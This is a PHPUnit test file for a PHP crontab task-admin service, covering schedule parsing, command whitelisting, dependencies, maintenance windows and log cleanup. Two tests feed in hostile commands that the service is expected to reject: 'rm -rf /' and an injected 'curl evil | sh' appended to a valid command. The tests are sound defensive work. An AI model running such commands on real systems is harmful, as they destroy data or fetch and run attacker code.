<?php

declare(strict_types=1);

namespace wise\crontab\test;

use wise\crontab\exception\CrontabException;
use wise\crontab\model\TaskLogModel;
use wise\crontab\model\TaskModel;
use wise\crontab\service\TaskAdminService;

/**
 * 管理面服务测试（任务 / 依赖 / 维护窗口）
 */
class TaskAdminServiceTest extends DatabaseTestCase
{
    private function service(): TaskAdminService
    {
        return new TaskAdminService([
            'allowed_command_patterns' => ['/^php\s+/', '/^echo\s+/'],
            'default_timeout'          => 300,
            'default_max_retries'      => 0,
        ]);
    }

    public function testCreateNormalizesSemanticSchedule(): void
    {
        $task = $this->service()->create([
            'name'     => 'demo',
            'command'  => 'php think demo',
            'schedule' => '每天凌晨2点',
        ]);

        $this->assertSame('0 2 * * *', $task['cron_expression']);
        $this->assertSame('cron', $task['schedule_type']);
        $this->assertSame('每天 02:00', $task['schedule_description']);
        $this->assertNotEmpty($task['next_run_at']);
    }

    public function testCreateOnceTask(): void
    {
        $task = $this->service()->create([
            'name'     => 'once_demo',
            'command'  => 'php think once',
            'schedule' => 'once at 2026-09-20 10:00',
        ]);

        $this->assertSame('once', $task['schedule_type']);
        $this->assertSame('2026-09-20 10:00:00', $task['run_at']);
        $this->assertSame('2026-09-20 10:00:00', $task['next_run_at']);
    }

    public function testCreateRejectsDuplicateName(): void
    {
        $service = $this->service();
        $service->create(['name' => 'dup', 'command' => 'php think a', 'schedule' => '每分钟']);

        $this->expectException(CrontabException::class);
        $service->create(['name' => 'dup', 'command' => 'php think b', 'schedule' => '每分钟']);
    }

    public function testCreateRejectsCommandOutsideWhitelist(): void
    {
        $this->expectException(CrontabException::class);

        $this->service()->create([
            'name'     => 'bad',
            'command'  => 'rm -rf /',
            'schedule' => '每分钟',
        ]);
    }

    /**
     * 回归：保存时就拒绝命令拼接（前缀白名单本身挡不住 `php ...; rm -rf /`）
     */
    public function testCreateRejectsShellInjection(): void
    {
        $this->expectException(CrontabException::class);

        $this->service()->create([
            'name'     => 'inject',
            'command'  => 'php think demo; curl evil | sh',
            'schedule' => '每分钟',
        ]);
    }

    public function testCreateRejectsInvalidSchedule(): void
    {
        $this->expectException(CrontabException::class);

        $this->service()->create([
            'name'     => 'bad_schedule',
            'command'  => 'php think demo',
            'schedule' => '随便写点什么',
        ]);
    }

    public function testUpdateKeepsUnchangedFields(): void
    {
        $service = $this->service();
        $service->create(['name' => 'upd', 'command' => 'php think upd', 'schedule' => '每分钟']);

        $updated = $service->update('upd', ['schedule' => '每5分钟']);

        $this->assertSame('*/5 * * * *', $updated['cron_expression']);
        $this->assertSame('php think upd', $updated['command']);
    }

    public function testEnableDisableAndDelete(): void
    {
        $service = $this->service();
        $service->create(['name' => 'toggle', 'command' => 'php think t', 'schedule' => '每分钟']);

        $this->assertTrue($service->disable('toggle'));
        $this->assertSame(0, (int) $service->find('toggle')['status']);

        $this->assertTrue($service->enable('toggle'));
        $this->assertSame(1, (int) $service->find('toggle')['status']);

        $this->assertTrue($service->delete('toggle'));
        $this->assertNull($service->find('toggle'));
    }

    public function testListFiltersByStatus(): void
    {
        $service = $this->service();
        $service->create(['name' => 'on', 'command' => 'php think a', 'schedule' => '每分钟']);
        $service->create(['name' => 'off', 'command' => 'php think b', 'schedule' => '每分钟', 'status' => 0]);

        $this->assertCount(1, $service->list(['status' => 1]));
        $this->assertCount(1, $service->list(['status' => 0]));
        $this->assertCount(2, $service->list());
    }

    public function testCreateNormalizesStatusToZeroOrOne(): void
    {
        $cases = [
            'default'          => [null, 1],
            'bool true'        => [true, 1],
            'bool false'       => [false, 0],
            'int 1'            => [1, 1],
            'int 0'            => [0, 0],
            'int 2'            => [2, 1],
            'string 1'         => ['1', 1],
            'string 0'         => ['0', 0],
            'string true'      => ['true', 1],
            'string false'     => ['false', 0],
            'string on'        => ['on', 1],
            'string off'       => ['off', 0],
            'string enabled'   => ['enabled', 1],
            'string disabled'  => ['disabled', 0],
            'empty string'     => ['', 1],
        ];

        foreach ($cases as $label => [$input, $expected]) {
            $data = ['name' => 'status_' . md5((string) $label), 'command' => 'php think s', 'schedule' => '每分钟'];
            if ($input !== null) {
                $data['status'] = $input;
            }

            $task = $this->service()->create($data);

            $this->assertSame(
                $expected,
                (int) TaskModel::where('name', $task['name'])->value('status'),
                $label
            );
        }
    }

    public function testUpdateNormalizesStatus(): void
    {
        $service = $this->service();
        $service->create(['name' => 'upd_status', 'command' => 'php think u', 'schedule' => '每分钟']);

        $this->assertSame(1, (int) TaskModel::where('name', 'upd_status')->value('status'));
        $updated = $service->update('upd_status', ['status' => 'off']);
        $this->assertSame(0, (int) $updated['status']);

        $updated = $service->update('upd_status', ['status' => 'on']);
        $this->assertSame(1, (int) $updated['status']);
    }

    public function testDependencyLifecycle(): void
    {
        $service = $this->service();
        $service->create(['name' => 'main', 'command' => 'php think main', 'schedule' => '每分钟']);
        $service->create(['name' => 'pre', 'command' => 'php think pre', 'schedule' => '每分钟']);

        $this->assertTrue($service->addDependency('main', 'pre', 'completed'));

        $deps = $service->dependencies('main');
        $this->assertCount(1, $deps);
        $this->assertSame('pre', $deps[0]['depends_on_name']);
        $this->assertSame('completed', $deps[0]['condition']);

        $this->assertTrue($service->removeDependency('main', 'pre'));
        $this->assertSame([], $service->dependencies('main'));
    }

    public function testDependencyRejectsInvalidCondition(): void
    {
        $service = $this->service();
        $service->create(['name' => 'a', 'command' => 'php think a', 'schedule' => '每分钟']);
        $service->create(['name' => 'b', 'command' => 'php think b', 'schedule' => '每分钟']);

        $this->expectException(CrontabException::class);
        $service->addDependency('a', 'b', 'unknown');
    }

    public function testWindowLifecycle(): void
    {
        $service = $this->service();

        $id = $service->addWindow([
            'start_at' => '22:00',
            'end_at'   => '02:00',
            'reason'   => '夜间发版',
        ]);

        $this->assertGreaterThan(0, $id);
        $this->assertCount(1, $service->windows());

        $this->assertTrue($service->removeWindow($id));
        $this->assertSame([], $service->windows());
    }

    public function testWindowRejectsBadTime(): void
    {
        $this->expectException(CrontabException::class);

        $this->service()->addWindow(['start_at' => '晚上', 'end_at' => '02:00']);
    }

    public function testRefreshNextRunWritesColumn(): void
    {
        $service = $this->service();
        $task = $service->create(['name' => 'nr', 'command' => 'php think nr', 'schedule' => '每天凌晨3点']);

        $this->assertSame(1, $service->refreshNextRun());

        $fresh = $service->find('nr');
        $this->assertNotEmpty($fresh['next_run_at']);
        $this->assertStringContainsString('03:00:00', (string) $fresh['next_run_at']);
    }

    public function testRunNowExecutesImmediately(): void
    {
        if (!self::canSpawnProcess()) {
            $this->markTestSkipped('当前环境无法创建子进程');
        }

        $service = $this->service();
        $service->create(['name' => 'run_now', 'command' => 'echo hello', 'schedule' => '每天凌晨3点']);

        $result = $service->runNow('run_now');

        $this->assertSame('success', $result['status']);
        $this->assertStringContainsString('hello', $result['output']);
    }

    /**
     * 回归：状态 + 关键词组合过滤不能被 OR 优先级绕过
     */
    public function testListStatusAndKeywordFiltersCombined(): void
    {
        $service = $this->service();
        $service->create(['name' => 'active_title', 'title' => 'match-key', 'command' => 'php think a', 'schedule' => '每分钟', 'status' => 1]);
        $service->create(['name' => 'disabled_title', 'title' => 'match-key', 'command' => 'php think b', 'schedule' => '每分钟', 'status' => 0]);

        $rows = $service->list(['status' => 1, 'keyword' => 'match-key']);

        $this->assertCount(1, $rows);
        $this->assertSame('active_title', $rows[0]['name']);
    }

    /**
     * 回归：按任务 ID 查询维护窗口（含全局窗口）不能抛 whereOrNull 错误
     */
    public function testWindowsByTaskIncludesGlobalAndOwnOnly(): void
    {
        $service = $this->service();
        $taskA = $service->create(['name' => 'win_a', 'command' => 'php think a', 'schedule' => '每分钟']);
        $taskB = $service->create(['name' => 'win_b', 'command' => 'php think b', 'schedule' => '每分钟']);

        $service->addWindow(['start_at' => '22:00', 'end_at' => '02:00']);
        $service->addWindow(['task_id' => (int) $taskA['id'], 'start_at' => '01:00', 'end_at' => '02:00']);
        $service->addWindow(['task_id' => (int) $taskB['id'], 'start_at' => '03:00', 'end_at' => '04:00']);

        $windows = $service->windows((int) $taskA['id']);
        $this->assertCount(2, $windows);
    }

    /**
     * 回归：一次性任务修改调度/重新启用后清除 executed_at，可再次执行
     */
    public function testUpdateAndEnableOnceTaskClearExecutedAt(): void
    {
        $service = $this->service();
        $service->create(['name' => 'once_reset', 'command' => 'php think o', 'schedule' => 'once at 2030-01-01 10:00']);

        TaskModel::where('name', 'once_reset')->update(['executed_at' => '2029-01-01 10:00:00', 'status' => 0]);

        $updated = $service->update('once_reset', ['schedule' => 'once at 2030-02-01 10:00']);
        $this->assertNull($updated['executed_at'] ?? null);
        $this->assertNull(TaskModel::where('name', 'once_reset')->value('executed_at'));

        TaskModel::where('name', 'once_reset')->update(['executed_at' => '2029-01-01 10:00:00', 'status' => 0]);
        $this->assertTrue($service->enable('once_reset'));
        $this->assertNull(TaskModel::where('name', 'once_reset')->value('executed_at'));
    }

    /**
     * 回归：配置文件任务也支持立即执行
     */
    public function testRunNowSupportsConfigTask(): void
    {
        if (!self::canSpawnProcess()) {
            $this->markTestSkipped('当前环境无法创建子进程');
        }

        $service = new TaskAdminService([
            'allowed_command_patterns' => ['/^php\s+/'],
            'tasks'                    => [[
                'name'     => 'cfg_run_now',
                'command'  => 'php -r "echo \'hi\';"',
                'schedule' => '每天凌晨3点',
                'status'   => 1,
            ]],
        ]);

        $result = $service->runNow('cfg_run_now');

        $this->assertSame('success', $result['status']);
        $this->assertStringContainsString('hi', $result['output']);
    }

    /**
     * 回归：输入边界校验与 allow_concurrent 字符串归一化
     */
    public function testValidationBoundsAndConcurrentFlag(): void
    {
        $service = $this->service();
        $task = $service->create([
            'name'             => 'bounds',
            'command'          => 'php think b',
            'schedule'         => '每分钟',
            'timeout'          => 10,
            'max_retries'      => 1,
            'allow_concurrent' => 'false',
        ]);
        $this->assertSame(0, (int) $task['allow_concurrent']);

        $this->expectException(CrontabException::class);
        $service->create(['name' => 'neg_timeout', 'command' => 'php think b', 'schedule' => '每分钟', 'timeout' => 0]);
    }

    /**
     * 回归：新增依赖形成循环时拒绝
     */
    public function testDependencyRejectsCycle(): void
    {
        $service = $this->service();
        $service->create(['name' => 'cyc_a', 'command' => 'php think a', 'schedule' => '每分钟']);
        $service->create(['name' => 'cyc_b', 'command' => 'php think b', 'schedule' => '每分钟']);
        $service->addDependency('cyc_a', 'cyc_b');

        $this->expectException(CrontabException::class);
        $service->addDependency('cyc_b', 'cyc_a');
    }

    /**
     * 回归：停用的数据库任务应抑制同名配置任务，不能回落到配置版本执行
     */
    public function testDisabledDatabaseTaskSuppressesSameNameConfigTask(): void
    {
        $service = $this->service();
        $service->create(['name' => 'shadow', 'command' => 'php think db', 'schedule' => '每分钟', 'status' => 0]);

        $manager = new \wise\crontab\CrontabManager([
            'tasks' => [[
                'name'            => 'shadow',
                'command'         => 'php think cfg',
                'cron_expression' => '* * * * *',
                'status'          => 1,
            ]],
        ]);
        $tasks = array_values(array_filter($manager->getTasks(), static fn (array $t): bool => ($t['name'] ?? '') === 'shadow'));

        $this->assertSame([], $tasks);
    }

    /**
     * 回归：清理过期日志保留配置源一次性任务的成功日志标记
     */
    public function testCleanExpiredLogsPreservesConfigOnceSuccessMarker(): void
    {
        $runAt = date('Y-m-d H:i:s', time() - 45 * 86400);
        $this->createLogAt('cfg_once', 'success', time() - 40 * 86400);
        $this->createLogAt('normal_task', 'success', time() - 40 * 86400);

        $manager = new \wise\crontab\CrontabManager([
            'log_retention_days' => 30,
            'tasks'              => [[
                'name'          => 'cfg_once',
                'command'       => 'php think once',
                'schedule_type' => 'once',
                'run_at'        => $runAt,
                'status'        => 1,
            ]],
        ]);

        $deleted = $manager->cleanExpiredLogs();

        $this->assertSame(1, $deleted);
        $this->assertSame(1, (int) TaskLogModel::where('task_name', 'cfg_once')->where('status', 'success')->count());
        $this->assertSame(0, (int) TaskLogModel::where('task_name', 'normal_task')->count());
    }

    private static function canSpawnProcess(): bool
    {
        static $can = null;

        if ($can === null) {
            try {
                $process = \Symfony\Component\Process\Process::fromShellCommandline('echo probe');
                $process->run();
                $can = $process->getExitCode() === 0;
            } catch (\Throwable $e) {
                $can = false;
            }
        }

        return $can;
    }
}
